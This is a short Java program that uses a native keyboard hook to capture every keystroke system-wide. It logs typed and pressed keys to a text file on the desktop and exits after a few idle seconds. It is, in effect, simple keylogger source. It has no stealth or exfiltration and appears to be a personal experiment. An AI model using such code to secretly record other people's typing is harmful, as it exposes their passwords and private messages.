package app;

import com.github.kwhat.jnativehook.GlobalScreen;
import com.github.kwhat.jnativehook.NativeHookException;
import com.github.kwhat.jnativehook.keyboard.NativeKeyEvent;
import com.github.kwhat.jnativehook.keyboard.NativeKeyListener;

import java.io.File;
import java.io.FileWriter;
import java.io.IOException;
import java.io.PrintWriter;
import java.util.Arrays;
import java.util.List;
import java.util.logging.Level;
import java.util.logging.Logger;

/**
 * @author David Salazar Mejia
 * @version 1.0
 * @email davidsm54@gmail.com
 * @date 30/08/2019
 * @time 10:59:12 AM
 */
public class KeyboardListener implements NativeKeyListener {

    private static String typed = "";
    private static String pressed = "";

    private static String rutaArchivo = "C:\\Users\\SOMA-DAVID\\Desktop\\tsjs.txt";

    private static FileWriter archivotxt = null;

    private static PrintWriter escritor = null;

    private static Integer contador = 0;

    private static Integer indice = 0;

    private static final List<Integer> lCode = Arrays.asList(new Integer[]{15, 29, 40});

    private static void cierraArchivoAutomatico() {
        Thread hilo = new Thread(() -> {
            while (true) {
                try {
                    Thread.sleep(1000);
                } catch (InterruptedException ex) {
                    Logger.getLogger(KeyboardListener.class.getName()).log(Level.SEVERE, null, ex);
                }
                contador++;
                System.err.println("\n\n\nCOntador: " + contador + "\n\n\n");

                if (contador >= 5 && archivotxt != null) {
                    try {
                        archivotxt.close();
                        System.exit(0);
                    } catch (IOException ex) {
                        Logger.getLogger(KeyboardListener.class.getName()).log(Level.SEVERE, null, ex);
                    }
                }
            }
        });
        hilo.start();
    }

    private static void escribeArchivo() {
        if (archivotxt == null && escritor == null) {
            File archivo = new File(rutaArchivo);

            if (archivo.exists()) {
                System.err.println("Ya existe un archivo con ese nombre");
                System.exit(0);
                return;
            }

            try {
                archivotxt = new FileWriter("C:\\Users\\SOMA-DAVID\\Desktop\\log.txt");

                escritor = new PrintWriter(archivotxt);
                cierraArchivoAutomatico();
            } catch (IOException ex) {
                Logger.getLogger(KeyboardListener.class.getName()).log(Level.SEVERE, null, ex);
            }
        }

        escritor.println("TYPED: " + typed + "\n"
                + "PRESSED: " + pressed + "\n\n");

        contador = 0;
    }

    public static void main(String[] args) {
        try {
            GlobalScreen.registerNativeHook();
        } catch (NativeHookException ex) {
//            Logger.getLogger(KeyboardListener.class.getName()).log(Level.SEVERE, null, ex);
        }

        GlobalScreen.addNativeKeyListener(new KeyboardListener());
    }

    @Override
    public void nativeKeyTyped(NativeKeyEvent e) {
        Integer keyCode = e.getKeyCode();

        if (lCode.contains(keyCode)) {
            return;
        }

        switch (e.getKeyCode()) {
            case 58:
                KeyboardListener.typed += "||";
                break;
            case 57:
                indice++;
                KeyboardListener.typed += " ";
                break;
            case 46:
                try {
                    if (indice > 0) {
                        KeyboardListener.typed = KeyboardListener.typed.substring(0, typed.length() - 1);
                    }
                } catch (Exception ex) {
                    System.err.println("errorrr:" + ex.getStackTrace());
                }
                break;
            case 14:
                try {
                    if (indice > 0) {
                        KeyboardListener.typed = KeyboardListener.typed.substring(0, typed.length() - 1);
                    }

                } catch (Exception ex) {
                    System.err.println("errorrr:" + ex.getStackTrace());
                }
                break;
            case 28:
                indice++;
                KeyboardListener.typed += "\n";
                break;
            case 42:
                KeyboardListener.typed += "|";
                break;
            default:
                indice++;
                KeyboardListener.typed += NativeKeyEvent.getKeyText(e.getKeyCode());
        }

        KeyboardListener.escribeArchivo();
    }

    @Override
    public void nativeKeyPressed(NativeKeyEvent e) {
        Integer keyCode = e.getKeyCode();

        if (lCode.contains(keyCode)) {
            return;
        }

        switch (e.getKeyCode()) {
            case 58:
                KeyboardListener.pressed += "||";
                break;
            case 57:
                indice++;
                KeyboardListener.pressed += " ";
                break;
            case 45:
                KeyboardListener.pressed += "X";
                break;
            case 41:
                KeyboardListener.pressed += "Ñ";
                break;
            case 3667:
                try {
                    if (indice > 0) {
                        KeyboardListener.pressed = KeyboardListener.pressed.substring(0, pressed.length() - 1);
                    }
                } catch (Exception ex) {
                    System.err.println("errorrr:" + ex.getStackTrace());
                }
                break;
            case 14:
                try {
                    if (indice > 0) {
                        KeyboardListener.pressed = KeyboardListener.pressed.substring(0, pressed.length() - 1);
                    }

                } catch (Exception ex) {
                    System.err.println("errorrr:" + ex.getStackTrace());
                }
                break;
            case 28:
                indice++;
                KeyboardListener.pressed += "\n";
                break;
            case 42:
                KeyboardListener.pressed += "|";
                break;
            default:
                indice++;
                KeyboardListener.pressed += NativeKeyEvent.getKeyText(e.getKeyCode());
        }

        KeyboardListener.escribeArchivo();
    }

    @Override
    public void nativeKeyReleased(NativeKeyEvent e) {
        return;
    }
}